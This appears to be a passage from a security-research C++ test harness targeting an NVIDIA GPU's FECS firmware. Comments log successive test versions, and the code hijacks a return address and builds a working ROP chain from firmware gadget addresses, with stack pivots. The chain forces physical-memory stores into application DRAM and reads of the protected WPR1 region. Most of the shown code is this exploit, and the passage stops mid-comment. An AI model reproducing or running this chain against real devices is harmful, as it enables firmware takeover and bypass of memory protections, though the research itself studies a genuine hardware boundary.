// SPDX-License-Identifier: GPL-2.0-only
// FECS physical external write validation (mode 12).
//
// Stock FECS method 0x67 only calls helper 0x509 with xdld (load).  This test
// reuses the method-0x67 handler tail at 0x36f8 with a controlled stack so the
// helper executes xdst (store) inside the hardware-permitted Window #1:
//   PA 0x00000000833F0000 (last 64 KiB page of 0x82000000..0x833fffff,
//   untouched cold-boot LPDDR5 tail outside the live nvkernel 16 MiB GPU pool)
// D12 v4 used target_sel=3 (sysncoh) at this safe PA and the chain returned /
// liveness / MEMIF restore succeeded, but HOST_INT_STATUS bit16 and
// PFB MMU_FAULT_100e4c=target were set by xdst itself, and the next MEMIF
// access wedged.  D12 v5 switched to target_sel=2 (syscoh) with a post-chain
// fault guard; it faulted identically while skipping the readback.  D12 v6
// (tag=1a78) repeated that with A3C=0x40 instead of 0xc0: the chain again
// completed cleanly but bit16 was still latched, and PFB MMU_FAULT_100e4c
// kept its stale boot value (no fresh fault address), so A3C bit7 is not the
// gate and the fault looks internal to the FECS MEMIF store path.
//
// D12 v7 (tag=39c1) rode the stock store tail end-to-end: MAILBOX0=1 MATCH,
// liveness OK, 0x628 SIGNAL-wait passed, destination MEMIF left configured —
// and HOST_INT_STATUS bit16 STILL latched, with 100e4c staying 0 on a fresh
// boot (no PFB fault record at all).  Store port2 is therefore not the gate
// either.  Exhausted: helper port0 x target_sel 2/3 x A3C 0x40/0xc0, stock
// port2 x A3C=0x40, TARGET 3/4 with bit31.
//
// D12 v8 is the final aperture discriminator: MEM_TARGET=0x80000000 (bit31
// only, TARGET=0) — the value the firmware's own helper dispatch uses for
// target_sel=1.  The baseline method 0x67 read uses arg=0x40000000 (r14=1 ->
// helper writes MEM_TARGET=0x80000000 and reports code 0x51 via MAILBOX6 +
// host IRQ bit0 through 0x7383, both restored); if that read succeeds, the
// stock-tail store runs with the host-written MEM_TARGET=0x80000000.  If
// bit16 latches again, every decoded physical store config has failed and
// D12 concludes: GA10F FECS MEMIF denies untranslated physical external
// stores while permitting physical reads in Windows #1/#2.
//
// D12 v8 live (tag=b3e2) concluded exactly that, and D12 v9 (mode 13) reopens
// the question on the address dimension, motivated by the persistent WPR
// asymmetry in every snapshot: WPR_ALLOW_READ (+0x1fa814)=0x00000cc0 differs
// from WPR_ALLOW_WRITE (+0x1fa818)=0x08000cc0, and WPR1_ADDR_LO/HI decode to
// a region that does not even contain the carveout all five store tests
// targeted.  Mode 13 runs the same proven stock-tail store at the KHNV1
// donor-pinned CPU DRAM page (pin_pa arg, the mode-11 infrastructure).
// D11 proved FECS reads there return 0xffffffff silently, so the
// authoritative verdict is the donor re-reading its own pinned page: marker
// (derived from the published sentinel) present = a physical store into
// Application DRAM; sentinel unchanged = denial is address-independent and
// FECS writes are closed.  The FECS method 0x67 readback is kept only as a
// bonus oracle (0xffffffff expected; anything else means reads see the
// write).  Chain2/restore is skipped in donor mode (the blind baseline must
// not be written back over the marker).  v9 also adds a read-only sweep of
// the FECS FBIF-class window +0x409600..+0x40968c (the D9 open question:
// FBIF_CTL / ALLOW_PHYS_NO_CTX / DMATRFBASE1).
//
// The return-address hijack from mode 7 enters a short ROP chain built below
// the active main stack in free DMEM stack space.  v7 chain (extent
// 0x2600..0x26a4, 8 bytes above the v6-proven 0x2698):
//   1. store-gadget frame (0xab7) restores D[0x27d0]=0x7ebf,
//   2. mpopret r4 frame loads r0..r2 = target MEMIF triple, pc=0x654: the
//      0x64c body applies the target MEMIF and pops the next frame,
//   3. mpopret r2 frame (gadget 0x6e04) loads r1=0x900, r0=source word and
//      enters the stock store tail at 0x6fbb (port2 xdst of D[0x900]),
//   4. the tail's mpopaddret $r8,0x4 frame restores main r4..r1 and leaves
//      the sp pivot delta in r0; its pc slot holds 0x283 (add sp,r0; ret),
//   5. pivot lands sp on D[0x27c8]=0x8b (mpopret r0), which returns to main
//      loop 0x7ebf from D[0x27d0] with r0 from D[0x27cc] and sp=0x27d4.
// Unlike v3-v6 the chain does not restore MEMIF afterwards: the stock tail
// leaves the destination MEMIF configured, exactly like a stock method 0x57
// does, and every following method 0x67 readback saves/restores whatever it
// finds, so the dirty triple persists by design until reboot.  Chain2 always
// rewrites the full ROP stack after the marker readback, so the (unbounded)
// method 0x67 handler stack never runs above live frames.
//
// FUC5P mpopret $rN ABI (verified in the live D12 v2 trap): the frame is laid
// out in *descending* register order from sp, i.e. [sp]=rN, [sp+4]=r(N-1),
// ..., [sp+4N]=r0, [sp+4(N+1)]=PC.  mpush $rN uses the same descending layout.
// mpopaddret $rN,imm pops rN..r0, adds imm to sp, then returns (verified
// against the 0x29a2 and 0x6e06 prologue pairings: imm == prologue add sp,-X).
// All manual frames below follow that order and zero the unused slots.
//
// Because the main-loop stack and registers are restored, the same chain can be
// run a second time with the frame5 r0 source word set to the original word to
// put it back.  Method 0x67 reads verify the marker between the two writes and
// the restored old word afterwards.  Any chain/poll timeout leaves FECS
// unusable -> reboot.
#include "fecs_common.hpp"

namespace nvgpu_audit {

using namespace fecs;

namespace {

constexpr u32 kMethodIdExtRead = 0x67u;
constexpr u32 kMethodIdGate = 0x68u;
constexpr u32 kGateEnableArg = 0xde02u;
constexpr u32 kGateFlagAddr = 0x200u;
constexpr u32 kGateFlagRestore = 1u;

constexpr u32 kTargetLow32 = 0x833F0000u; // default (carveout tail) target; donor runs override
constexpr u32 kTargetSel3MemTarget = 0x80000003u; // sysncoh aperture (D11 DRAM-sweep read config)
constexpr u32 kTargetMemA38 = 0u;
constexpr u32 kTargetMemA3c = 0x40u; // stock 0x6e06 value; v5/v6 faulted with 0xc0 and 0x40 on port0
constexpr u32 kFecsMailbox7 = 0x00040981cu;   // stock store tail writes 0x2222 here
constexpr u32 kFecsScratch630 = 0x000409630u;
constexpr u32 kFecsScratch634 = 0x000409634u;

constexpr u32 kReadScratchAddr = 0x900u; // DMEM word the stock tail stores and transmits

// FECS IMEM gadget addresses verified in fecs_app.asm / fecs_app_code.bin.
constexpr u32 kStubMpopRetR0 = 0x0000008bu;      // mpopret $r0
constexpr u32 kStubMpopRetR2 = 0x00006e04u;      // mpopret $r2 (standalone)
constexpr u32 kStubMpopRetR4 = 0x00000602u;      // mpopret $r4
constexpr u32 kStubAddSpR0Ret = 0x00000283u;     // unaligned add $sp $r0 ; ret
constexpr u32 kStubMemifWriteTail = 0x00000654u; // 0x64c body after mpush
constexpr u32 kStubStockStoreTail = 0x00006fbbu; // 0x6e06 store tail: $xtargets=0x2000 .. mpopaddret
constexpr u32 kStubStoreMinus1 = 0x00000ab7u;    // r9=r0-1; st D[r1],r9; mpopret r4
constexpr u32 kStubMainLoop = 0x00007ebfu;       // main loop continuation after lcall 0x306e

// ROP scratch stack below the active main stack (0x27d4).  Free DMEM stack
// space, well below main's stack and well above the helper's scratch area.
// Every mpopret $rN frame uses the verified descending layout:
//   [sp]=rN, [sp+4]=r(N-1), ..., [sp+4N]=r0, [sp+4(N+1)]=PC.
constexpr u32 kRopBase = 0x2600u;
constexpr u32 kRopEntry = kRopBase;                  // 0x2600 -> 0x602 (mpopret r4)

// frame1 (mpopret r4 -> 0xab7) at 0x2604..0x261c: st D[0x27d0] = 0x7ebf.
constexpr u32 kFrame1 = kRopBase + 0x04u;            // 0x2604
constexpr u32 kFrame1R4 = kFrame1 + 0x00u;           // 0x2604 -> r4=0
constexpr u32 kFrame1R3 = kFrame1 + 0x04u;           // 0x2608 -> r3=0
constexpr u32 kFrame1R2 = kFrame1 + 0x08u;           // 0x260c -> r2=0
constexpr u32 kFrame1R1 = kFrame1 + 0x0cu;           // 0x2610 -> r1=0x27d0
constexpr u32 kFrame1R0 = kFrame1 + 0x10u;           // 0x2614 -> r0=0x7ec0 (minus 1 = 0x7ebf)
constexpr u32 kFrame1Pc = kFrame1 + 0x14u;           // 0x2618 -> 0xab7

// frame2 (mpopret r4 -> 0xab7) at 0x261c..0x2634: st D[0x27cc] = 0xcac.
constexpr u32 kFrame2 = kFrame1Pc + 0x04u;           // 0x261c
constexpr u32 kFrame2R4 = kFrame2 + 0x00u;           // 0x261c -> r4=0
constexpr u32 kFrame2R3 = kFrame2 + 0x04u;           // 0x2620 -> r3=0
constexpr u32 kFrame2R2 = kFrame2 + 0x08u;           // 0x2624 -> r2=0
constexpr u32 kFrame2R1 = kFrame2 + 0x0cu;           // 0x2628 -> r1=0x27cc
constexpr u32 kFrame2R0 = kFrame2 + 0x10u;           // 0x262c -> r0=0xcad (minus 1 = 0xcac)
constexpr u32 kFrame2Pc = kFrame2 + 0x14u;           // 0x2630 -> 0xab7

// frame3 (mpopret r4 -> 0xab7) at 0x2634..0x2650: st D[0x27c8] = 0x8b.
constexpr u32 kFrame3 = kFrame2Pc + 0x04u;           // 0x2634
constexpr u32 kFrame3R4 = kFrame3 + 0x00u;           // 0x2634 -> r4=0
constexpr u32 kFrame3R3 = kFrame3 + 0x04u;           // 0x2638 -> r3=0
constexpr u32 kFrame3R2 = kFrame3 + 0x08u;           // 0x263c -> r2=0
constexpr u32 kFrame3R1 = kFrame3 + 0x0cu;           // 0x2640 -> r1=0x27c8
constexpr u32 kFrame3R0 = kFrame3 + 0x10u;           // 0x2644 -> r0=0x8c (minus 1 = 0x8b)
constexpr u32 kFrame3Pc = kFrame3 + 0x14u;           // 0x2648 -> 0xab7

// frame4 (mpopret r4 -> 0x654) at 0x2650..0x2668: target MEMIF triple.
constexpr u32 kFrame4 = kFrame3Pc + 0x04u;           // 0x2650
constexpr u32 kFrame4R4 = kFrame4 + 0x00u;           // 0x2650 -> r4=0
constexpr u32 kFrame4R3 = kFrame4 + 0x04u;           // 0x2654 -> r3=0
constexpr u32 kFrame4R2 = kFrame4 + 0x08u;           // 0x2658 -> r2=target A3C=0x40
constexpr u32 kFrame4R1 = kFrame4 + 0x0cu;           // 0x265c -> r1=target A38=0
constexpr u32 kFrame4R0 = kFrame4 + 0x10u;           // 0x2660 -> r0=target MEM_BASE
constexpr u32 kFrame4Pc = kFrame4 + 0x14u;           // 0x2664 -> 0x654

// frame5 (mpopret r2 -> 0x6fbb) at 0x2668..0x2678: stock store tail args.
constexpr u32 kFrame5 = kFrame4Pc + 0x04u;           // 0x2668
constexpr u32 kFrame5R2 = kFrame5 + 0x00u;           // 0x2668 -> r2=0
constexpr u32 kFrame5R1 = kFrame5 + 0x04u;           // 0x266c -> r1=0x900 (st target)
constexpr u32 kFrame5R0 = kFrame5 + 0x08u;           // 0x2670 -> r0=source word
constexpr u32 kFrame5Pc = kFrame5 + 0x0cu;           // 0x2674 -> 0x6fbb

// frame6 (mpopaddret r8,0x4 frame) at 0x2678..0x26a4: consumed by the tail
// epilogue.  r8..r5 are don't-care; r4..r1 restore the main-loop values,
// r0 carries the sp pivot delta, the gap word is skipped by the +4, and the
// pc slot holds the add sp,r0;ret gadget.
constexpr u32 kFrame6 = kFrame5Pc + 0x04u;           // 0x2678
constexpr u32 kFrame6R8 = kFrame6 + 0x00u;           // 0x2678 -> r8=0
constexpr u32 kFrame6R7 = kFrame6 + 0x04u;           // 0x267c -> r7=0
constexpr u32 kFrame6R6 = kFrame6 + 0x08u;           // 0x2680 -> r6=0
constexpr u32 kFrame6R5 = kFrame6 + 0x0cu;           // 0x2684 -> r5=0
constexpr u32 kFrame6R4 = kFrame6 + 0x10u;           // 0x2688 -> r4=main 0x18700
constexpr u32 kFrame6R3 = kFrame6 + 0x14u;           // 0x268c -> r3=main 0
constexpr u32 kFrame6R2 = kFrame6 + 0x18u;           // 0x2690 -> r2=main 0xcb0
constexpr u32 kFrame6R1 = kFrame6 + 0x1cu;           // 0x2694 -> r1=main 0xcb4
constexpr u32 kFrame6R0 = kFrame6 + 0x20u;           // 0x2698 -> r0=pivot delta
constexpr u32 kFrame6Gap = kFrame6 + 0x24u;          // 0x269c -> skipped (+4)
constexpr u32 kFrame6Pc = kFrame6 + 0x28u;           // 0x26a0 -> 0x283 (add sp,r0; ret)

constexpr u32 kTopReturnSlot = 0x27d0u;
constexpr u32 kTopPivotDelta = 0x27d4u;
constexpr u32 kTopPivotPc = 0x27d8u;
constexpr u32 kFinalPcSlot = 0x27c8u;
constexpr u32 kFinalR0Slot = 0x27ccu;

// Entry hijack: after the trigger's mpopret r0 at 0x8b, sp=0x27dc; the pivot
// gadget add sp,r0;ret walks sp back to kRopBase.
constexpr u32 kPivotDelta1 = kRopBase - (kTopPivotDelta + 0x08u); // 0x2600 - 0x27dc
// Tail pivot: after mpopaddret's ret consumes [0x26a0], sp=0x26a4; add sp,r0
// (r0=kPivotDelta2) walks sp to kFinalPcSlot, then ret enters 0x8b.
constexpr u32 kPivotDelta2 = kFinalPcSlot - (kFrame6Pc + 0x04u);  // 0x27c8 - 0x26a4

// Main loop's live r0..r4 values at 0x7ebf (restored by the final ROP frame).
constexpr u32 kMainR0 = 0x00000cacu;
constexpr u32 kMainR1 = 0x00000cb4u;
constexpr u32 kMainR2 = 0x00000cb0u;
constexpr u32 kMainR3 = 0u;
constexpr u32 kMainR4 = 0x00018700u;

struct MemifVals {
    u32 base;
    u32 a38;
    u32 a3c;
};

struct ChainOutcome {
    bool stack_ok = false;
    bool trigger_ok = false;
    bool mailbox_seen = false;
    bool mailbox_match = false;
    bool liveness_ok = false;
    bool memif_target_ok = false;
    bool write_faulted = false;
    bool hung = false;
};

bool memifMatches(const Port& port, const MemifVals& vals) {
    return port.readRaw(kFecsMemBase) == vals.base &&
           port.readRaw(kFecsMemA38) == vals.a38 &&
           port.readRaw(kFecsMemA3c) == vals.a3c;
}

bool pingQueue(const Port& port, AppendFn append, const char* tag) {
    char line[256];
    port.write(kFecsMailbox0, 0u, "MAILBOX0 clear for method 0x15 ping");
    if (port.readRaw(kFecsMailbox0) != 0u) {
        append("  method 0x15 ping skipped: MAILBOX0 did not clear\n");
        return false;
    }
    port.write(kFecsMethodData, 0u, "METHOD_DATA arg=0 for method 0x15 ping");
    port.write(kFecsMethodPush, kMethodIdPing, "METHOD_PUSH method 0x15 ping");
    u32 value = 0, tries = 0;
    const bool ok = pollMailbox(port, 1u, &value, &tries);
    std::snprintf(line, sizeof(line),
                  "  method 0x15 ping (%s): tries=%u/%u MAILBOX0=0x%08x %s\n",
                  tag, tries, kPollTries, value, ok ? "OK" : "TIMEOUT");
    append(line);
    return ok;
}

struct ExtReadResult {
    bool seen = false;
    u32 status = 0;
    u32 result = 0;
    u32 tries = 0;
};

ExtReadResult readTargetWord(const Port& port, u32 addr_low, u32 method_arg,
                             AppendFn append, const char* tag) {
    ExtReadResult r = {};
    char line[320];
    port.write(kFecsMailbox4, addr_low, "MAILBOX4 target low32");
    port.write(kFecsMailbox1, kMailboxSentinel, "MAILBOX1 result sentinel");
    port.write(kFecsMailbox0, 0u, "MAILBOX0 clear before method 0x67");
    port.write(kFecsMethodData, method_arg, "METHOD_DATA method 0x67 arg");
    port.write(kFecsMethodPush, kMethodIdExtRead, "METHOD_PUSH method 0x67");
    r.seen = pollRegChanged(port, kFecsMailbox0, 0u, &r.status, &r.tries);
    r.result = port.read(kFecsMailbox1, "MAILBOX1 result");
    std::snprintf(line, sizeof(line),
                  "  method 0x67 (%s): arg=0x%08x pa_low=0x%08x status=0x%08x(tries=%u/%u) "
                  "mailbox1=0x%08x %s\n",
                  tag, method_arg, addr_low, r.status, r.tries, kPollTries, r.result,
                  !r.seen ? "TIMEOUT" : (r.status == 1u ? "ST_OK" :
                  (r.status == 2u ? "GATE_REJECT" : "UNEXPECTED_STATUS")));
    append(line);
    return r;
}

struct RopWord {
    u32 addr;
    u32 value;
    const char* what;
};

bool writeRopWords(const Port& port, AppendFn append, const RopWord* words, size_t count,
                   bool verbose);

bool writeInitialRopStack(const Port& port, AppendFn append, u32 source_word,
                          u32 target_mem_base, bool verbose) {
    const RopWord words[] = {
        { kTopPivotDelta, kPivotDelta1, "top pivot delta D[0x27d4]" },
        { kTopPivotPc, kStubAddSpR0Ret, "top pivot gadget D[0x27d8]" },
        { kRopEntry, kStubMpopRetR4, "ROP entry 0x602 (mpopret r4)" },
        { kFrame1R4, 0u, "frame1 r4=0" },
        { kFrame1R3, 0u, "frame1 r3=0" },
        { kFrame1R2, 0u, "frame1 r2=0" },
        { kFrame1R1, kTopReturnSlot, "frame1 r1=store address D[0x27d0]" },
        { kFrame1R0, kStubMainLoop + 1u, "frame1 r0=0x7ec0 (writes 0x7ebf)" },
        { kFrame1Pc, kStubStoreMinus1, "frame1 pc -> store gadget 0xab7" },
        { kFrame2R4, 0u, "frame2 r4=0" },
        { kFrame2R3, 0u, "frame2 r3=0" },
        { kFrame2R2, 0u, "frame2 r2=0" },
        { kFrame2R1, kFinalR0Slot, "frame2 r1=store address D[0x27cc]" },
        { kFrame2R0, kMainR0 + 1u, "frame2 r0=0xcad (writes 0xcac)" },
        { kFrame2Pc, kStubStoreMinus1, "frame2 pc -> store gadget 0xab7" },
        { kFrame3R4, 0u, "frame3 r4=0" },
        { kFrame3R3, 0u, "frame3 r3=0" },
        { kFrame3R2, 0u, "frame3 r2=0" },
        { kFrame3R1, kFinalPcSlot, "frame3 r1=store address D[0x27c8]" },
        { kFrame3R0, kStubMpopRetR0 + 1u, "frame3 r0=0x8c (writes 0x8b)" },
        { kFrame3Pc, kStubStoreMinus1, "frame3 pc -> store gadget 0xab7" },
        { kFrame4R4, 0u, "frame4 r4=0" },
        { kFrame4R3, 0u, "frame4 r3=0" },
        { kFrame4R2, kTargetMemA3c, "frame4 r2=target A3C=0x40" },
        { kFrame4R1, kTargetMemA38, "frame4 r1=target A38=0" },
        { kFrame4R0, target_mem_base, "frame4 r0=target MEM_BASE" },
        { kFrame4Pc, kStubMemifWriteTail, "frame4 pc=0x654 internal write tail" },
        { kFrame5R2, 0u, "frame5 r2=0" },
        { kFrame5R1, kReadScratchAddr, "frame5 r1=0x900 stock-tail st target" },
        { kFrame5R0, source_word, "frame5 r0=source word" },
        { kFrame5Pc, kStubStockStoreTail, "frame5 pc=0x6fbb stock store tail (port2)" },
        { kFrame6R8, 0u, "frame6 r8=0" },
        { kFrame6R7, 0u, "frame6 r7=0" },
        { kFrame6R6, 0u, "frame6 r6=0" },
        { kFrame6R5, 0u, "frame6 r5=0" },
        { kFrame6R4, kMainR4, "frame6 r4=main 0x18700" },
        { kFrame6R3, kMainR3, "frame6 r3=main 0" },
        { kFrame6R2, kMainR2, "frame6 r2=main 0xcb0" },
        { kFrame6R1, kMainR1, "frame6 r1=main 0xcb4" },
        { kFrame6R0, kPivotDelta2, "frame6 r0=stack pivot delta" },
        { kFrame6Gap, 0u, "frame6 gap word (skipped by mpopaddret +4)" },
        { kFrame6Pc, kStubAddSpR0Ret, "frame6 pc -> add sp,r0; ret 0x283" },
    };
    return writeRopWords(port, append, words, sizeof(words) / sizeof(words[0]), verbose);
}

bool writeRopWords(const Port& port, AppendFn append, const RopWord* words, size_t count,
                   bool verbose) {
    port.setVerbose(verbose);
    for (size_t i = 0; i < count; i++) {
        const RopWord& w = words[i];
        bool wrote = writeDmemVia2f(port, w.addr, w.value, append, w.what, true);
        // tag=9ccb: the post-eviction failure site is a specific word
        // (D[0x27d4] "top pivot delta" — live main-loop scratch), and a burst
        // retry can win the race.  Retry the failed word in place first (cheaper
        // and less disruptive than rewriting the whole stack).
        for (u32 attempt = 1; !wrote && attempt <= 2u; attempt++) {
            char rline[192];
            std::snprintf(rline, sizeof(rline),
                          "  ROP stack word %s (addr=0x%04x) failed (attempt %u); pinging and retrying word\n",
                          w.what, w.addr, attempt);
            append(rline);
            if (!pingQueue(port, append, "stack word retry")) {
                break;
            }
            wrote = writeDmemVia2f(port, w.addr, w.value, append, w.what, true);
        }
        if (!wrote) {
            port.setVerbose(true);
            char fline[160];
            std::snprintf(fline, sizeof(fline),
                          "  ROP stack write FAILED at word %s (addr=0x%04x value=0x%08x)\n",
                          w.what, w.addr, w.value);
            append(fline);
            return false;
        }
    }
    port.setVerbose(true);
    return true;
}

ChainOutcome runPlainXdstChain(const Port& port, AppendFn append, u32 source_word,
                               u32 target_mem_base, u32 mem_target_host) {
    ChainOutcome out = {};
    char line[384];

    bool stack_ok = writeInitialRopStack(port, append, source_word,
                                         target_mem_base, false);
    // The post-eviction FECS state (right after a successful mode-15 unbind)
    // occasionally fails the ~40-word ROP stack burst transiently — a second
    // run in the same boot always succeeded (tags 181d/9e61).  Retry twice.
    for (u32 attempt = 1; !stack_ok && attempt <= 2u; attempt++) {
        std::snprintf(line, sizeof(line),
                      "  ROP stack write failed (attempt %u); retrying after liveness ping\n",
                      attempt);
        append(line);
        svcSleepThread(50000000ULL); // 50 ms
        if (!pingQueue(port, append, "stack-retry liveness")) {
            break;
        }
        stack_ok = writeInitialRopStack(port, append, source_word,
                                        target_mem_base, true); // verbose retry: show failing word
    }
    out.stack_ok = stack_ok;
    if (!stack_ok) {
        out.hung = true;
        append("  ROP stack write failed after retries; aborting before MEMIF/ROP trigger — reboot required\n");
        return out;
    }

    // MEM_TARGET is host-writable (D8/D9 read matrix).  The read path's helper
    // sets the aperture from target_sel; the stock store tail never sets it,
    // so the host writes the same aperture the baseline read used.
    port.write(kFecsMemTarget, mem_target_host, "MEM_TARGET host write (sel=3 aperture)");
    const u32 mem_target_rb = port.read(kFecsMemTarget, "MEM_TARGET readback");
    if (mem_target_rb != mem_target_host) {
        append("  MEM_TARGET host write did not stick; aborting before ROP trigger\n");
        return out;
    }

    port.write(kFecsMailbox0, 0u, "MAILBOX0 clear for stock-tail trigger");
    if (port.readRaw(kFecsMailbox0) != 0u) {
        append("  MAILBOX0 did not clear; skipping ROP trigger\n");
        return out;
    }

    // Last method 0x2f write installs the hijacked return slot D[0x27d0]=0x8b.
    const bool trigger = writeDmemVia2f(port, kTopReturnSlot, kStubMpopRetR0, append,
                                        "ROP trigger D[0x27d0]=0x8b");
    out.trigger_ok = trigger;
    if (!trigger) {
        out.hung = true;
        append("  ROP trigger method did not complete; FECS likely unusable — reboot required\n");
        return out;
    }

    // The stock tail signals completion with MAILBOX0=1 (same as any method).
    u32 mb0 = 0;
    u32 tries = 0;
    const bool seen = pollMailbox(port, 1u, &mb0, &tries);
    out.mailbox_seen = seen;
    out.mailbox_match = seen && (mb0 == 1u);
    std::snprintf(line, sizeof(line),
                  "  ROP stock-tail completion: MAILBOX0=0x%08x (tries=%u/%u) %s\n",
                  mb0, tries, kPollTries, out.mailbox_match ? "MATCH" : "TIMEOUT");
    append(line);

    if (!out.mailbox_match) {
        out.hung = true;
        append("  ROP chain did not reach the stock-tail MAILBOX0 write; treating as stalled/corrupt — reboot required\n");
        port.read(kFecsCpuctl, "FECS CPUCTL post-chain-failure");
        port.read(kFecsTracePc, "FECS TRACEPC post-chain-failure");
        port.read(kFecsXferStatus, "FECS XFER_STATUS post-chain-failure");
        port.read(kFecsMemBase, "FECS MEMIF MEM_BASE post-chain-failure");
        port.read(kFecsMemA38, "FECS MEMIF +0xa38 post-chain-failure");
        port.read(kFecsMemA3c, "FECS MEMIF +0xa3c post-chain-failure");
        port.read(kFecsMemTarget, "FECS MEMIF MEM_TARGET post-chain-failure");
        logGpuMmuPgraphSnapshot(port, "post-chain-failure", append);
        return out;
    }

    // A method 0x15 ping proves the chain returned to the main loop with a usable
    // stack/register state (not just that the tail reached its MAILBOX0 write).
    out.liveness_ok = pingQueue(port, append, "post-xdst chain liveness");
    if (!out.liveness_ok) {
        out.hung = true;
        append("  post-xdst liveness ping failed; main loop/stack not restored — reboot required\n");
        port.read(kFecsCpuctl, "FECS CPUCTL post-ping timeout");
        port.read(kFecsTracePc, "FECS TRACEPC post-ping timeout");
        port.read(kFecsXferStatus, "FECS XFER_STATUS post-ping timeout");
        port.read(kFecsMemBase, "FECS MEMIF MEM_BASE post-ping timeout");
        port.read(kFecsMemA38, "FECS MEMIF +0xa38 post-ping timeout");
        port.read(kFecsMemA3c, "FECS MEMIF +0xa3c post-ping timeout");
        port.read(kFecsMemTarget, "FECS MEMIF MEM_TARGET post-ping timeout");
        logGpuMmuPgraphSnapshot(port, "post-ping timeout", append);
        return out;
    }

    const u32 hostint_post = port.read(kFecsHostIntStatus, "FECS HOST_INT_STATUS post-chain");
    out.write_faulted = (hostint_post & 0x00010000u) != 0u;
    // Re-bind diagnostic (tag=9ccb): if the host re-bound a context while the
    // chain ran, or the deferred unbind bookkeeping still closed the gate, these
    // two registers show it directly.
    port.read(kFecsCurrentCtx, "FECS CURRENT_CTX post-chain (re-bind diagnostic)");
    port.read(kFecsMemArbPtr, "FECS ARB_CTX_PTR post-chain (re-bind diagnostic)");
    port.read(kFecsXferStatus, "FECS XFER_STATUS post-chain");
    port.read(kPfbMmuFaultStatus, "PFB MMU_FAULT_STATUS post-chain");
    port.read(kPfbMmuFaultAddrLo, "PFB MMU_FAULT_100e4c post-chain");
    port.read(kPfbMmuFaultAddrHi, "PFB MMU_FAULT_100e54 post-chain");

    // The stock tail leaves the destination MEMIF configured (stock method 0x57
    // behaves the same); 0x654 applied the target triple before the store.
    const MemifVals target_memif = { target_mem_base, kTargetMemA38, kTargetMemA3c };
    const MemifVals after = {
        port.read(kFecsMemBase, "MEMIF MEM_BASE post-chain"),
        port.read(kFecsMemA38, "MEMIF +0xa38 post-chain"),
        port.read(kFecsMemA3c, "MEMIF +0xa3c post-chain"),
    };
    out.memif_target_ok =
        (after.base == target_memif.base && after.a38 == target_memif.a38 &&
         after.a3c == target_memif.a3c);
    std::snprintf(line, sizeof(line),
                  "  MEMIF after stock tail: base=0x%08x a38=0x%08x a3c=0x%08x want target "
                  "0x%08x/0x%08x/0x%08x %s (dest MEMIF left configured, like stock method 0x57)\n",
                  after.base, after.a38, after.a3c, target_memif.base, target_memif.a38,
                  target_memif.a3c, out.memif_target_ok ? "OK" : "MISMATCH");
    append(line);

    // Give the next method 0x67 a clean MEM_TARGET again (it sets its own).
    port.write(kFecsMemTarget, 0u, "MEM_TARGET restore 0 after chain");
    const u32 mem_target_back = port.read(kFecsMemTarget, "MEM_TARGET restore readback");
    std::snprintf(line, sizeof(line),
                  "  MEM_TARGET restore after chain: 0x%08x %s\n",
                  mem_target_back, mem_target_back == 0u ? "OK" : "MISMATCH");
    append(line);

    if (out.write_faulted) {
        out.hung = true;
        append("  xdst set HOST_INT_STATUS fault_during_ctxsw bit16; skipping next "
               "method 0x67 readback to avoid wedged MEMIF — reboot required\n");
    }
    return out;
}

// ---------------------------------------------------------------------------
// D29/D30: firmware-style MEM_TARGET=0 load hijack.
//
// Method 0x67 always runs helper 0x509 with mode word D[sp]=1, which writes the
// bit31 physical override into MEM_TARGET (0x80000002/3/4 or 0x80000000).  That
// override path is what hard-froze the console on WPR1 reads.  FECS's own boot
// load (DMATRFBASE=0x00800000 FBOFFS=0x3f700, PA 0x8003f700 inside WPR1) ran
// with MEM_TARGET=0 and no bound context, a helper path no test has used.
//
// The chain re-enters the 0x67 handler at 0x36f8, after the handler's own
// "D[sp]=1, D[sp+4]=1" stores, so the chain supplies the mode word itself:
//   0x509 mode D[S]   : 0 -> reports 0x52 via 0x7383 (host IRQ bit0 handshake)
//                           and writes MEM_TARGET=0
//                       2 -> MEM_TARGET=1, no report
//   0x509 load D[S+4] : 1 -> xdld (load into D[0x900])
//   0x509 wait D[S+8] : the handler writes 2 (xdwait) at 0x36fd
// The handler tail then sends D[0x900] to MAILBOX1, restores MEMIF from r3/r2/r1,
// writes MAILBOX0=1, does add sp 0xc and mpopret r4 into the pivot frame.
//
// Layout (frames 1-4 are the D12 store chain's, verified live):
//   0x2664 frame5L (mpopret r2 at 0x66f): r2,r1,r0 unused, pc=0x602
//   0x2674 frame6L (mpopret r4 at 0x602): r4=0 (r14 select), r3/r2/r1 = old
//          MEMIF base/a38/a3c, r0 = target low32 (r11 = low byte), pc=0x36f8
//   0x268c S: mode word, load flag, wait flag
//   0x2698 epilogue (mpopret r4 at 0x3738): main-loop r4..r1, r0 = pivot delta,
//          pc=0x283 -> sp 0x27c8 -> 0x8b -> main loop 0x7ebf
// Gadgets: fecs_app.asm 0x36f8 (mov r9 2), 0x370b (lcall 0x509), 0x3738
// (mpopret r4), 0x509..0x602 (helper), 0x654/0x66f (MEMIF write, mpopret r2).
constexpr u32 kStub67HandlerTail = 0x000036f8u;
constexpr u32 kLFrame5 = kFrame4Pc + 0x04u;          // 0x2664 (kFrame4Pc = 0x2660)
constexpr u32 kLFrame5Pc = kLFrame5 + 0x0cu;         // 0x2670 -> 0x602
constexpr u32 kLFrame6 = kLFrame5Pc + 0x04u;         // 0x2674
constexpr u32 kLFrame6Pc = kLFrame6 + 0x14u;         // 0x2688 -> 0x36f8
constexpr u32 kLStack = kLFrame6Pc + 0x04u;          // 0x268c = handler sp S
constexpr u32 kLEpi = kLStack + 0x0cu;               // 0x2698 (after add sp 0xc)
constexpr u32 kLEpiPc = kLEpi + 0x14u;               // 0x26ac -> 0x283
constexpr u32 kLPivotDelta = kFinalPcSlot - (kLEpiPc + 0x04u); // 0x27c8 - 0x26b0
static_assert(kFrame4Pc == 0x2660u && kLFrame5 == 0x2664u && kLFrame6 == 0x2674u &&
                  kLStack == 0x268cu && kLEpi == 0x2698u && kLPivotDelta == 0x118u,
              "load chain layout");
static_assert(kLEpiPc + 0x04u < kFinalPcSlot, "load chain below main stack");

constexpr u32 kLoadReportCode = 0x52u; // 0x509 mode!=1,2 -> lcall 0x7383 r10=0x52
constexpr u32 kWprDumpBase = 0x8003f700u; // boot leftover DMATRF source in WPR1
constexpr u32 kWprDumpWords = 16u;
constexpr u32 kWpr1Lo = 0x80000000u;
constexpr u32 kWpr1Hi = 0x807f0000u; // 1fa81c/1fa820 decode: 0x80000000..0x807effff

struct LoadVariant {
    u32 mode_word;
    u32 a3c;
    const char* name;
};
// Handler-identical MEMIF (A38=0 A3C=0xc0) first, then the 0x6e06 ctx-load
